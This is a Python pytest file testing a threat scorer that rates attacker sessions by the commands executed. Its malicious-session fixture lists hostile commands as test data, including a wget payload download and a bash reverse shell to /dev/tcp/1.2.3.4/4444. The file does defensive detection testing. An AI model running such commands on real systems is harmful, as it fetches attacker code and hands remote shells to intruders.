"""Tests for the ML threat scorer (built-in fallback model)."""

import sys
import os

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from analysis.ml_scorer import MLThreatScorer, FEATURE_NAMES


@pytest.fixture
def scorer():
    return MLThreatScorer({"enabled": True, "model_path": "/nonexistent/model.pkl"})


def _session(commands, **kw):
    base = {
        "commands_executed": [{"command": c} for c in commands],
        "successful_auth": kw.get("successful_auth", False),
        "tags": kw.get("tags", []),
        "malware_samples": kw.get("malware_samples", []),
    }
    return base


def test_features_have_fixed_order(scorer):
    feats = scorer.extract_features(_session(["ls", "whoami"]))
    assert list(feats.keys()) == FEATURE_NAMES


def test_benign_scores_low(scorer):
    result = scorer.score(_session(["ls", "pwd", "whoami"]))
    assert result["model"] == "builtin"
    assert result["score"] <= 3


def test_malicious_scores_high(scorer):
    result = scorer.score(
        _session(
            [
                "wget http://x/m.sh",
                "chmod +x m.sh",
                "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
                "crontab -e",
                "sudo -l",
            ],
            successful_auth=True,
            tags=["reverse_shell", "persistence"],
            malware_samples=["abc"],
        )
    )
    assert result["score"] >= 8


def test_ranking_is_monotonic(scorer):
    benign = scorer.score(_session(["ls"]))
    nasty = scorer.score(
        _session(["wget http://x/m.sh", "bash -i"], malware_samples=["h"])
    )
    assert nasty["score"] > benign["score"]


def test_probability_bounded(scorer):
    for cmds in ([], ["ls"], ["wget x"] * 50):
        p = scorer.score(_session(cmds))["probability"]
        assert 0.0 <= p <= 1.0


def test_empty_session_does_not_crash(scorer):
    result = scorer.score(_session([]))
    assert result["score"] == pytest.approx(result["score"], abs=0)


def test_missing_model_falls_back_to_builtin(scorer):
    assert scorer._sk_model is None
    assert scorer.score(_session(["ls"]))["model"] == "builtin"
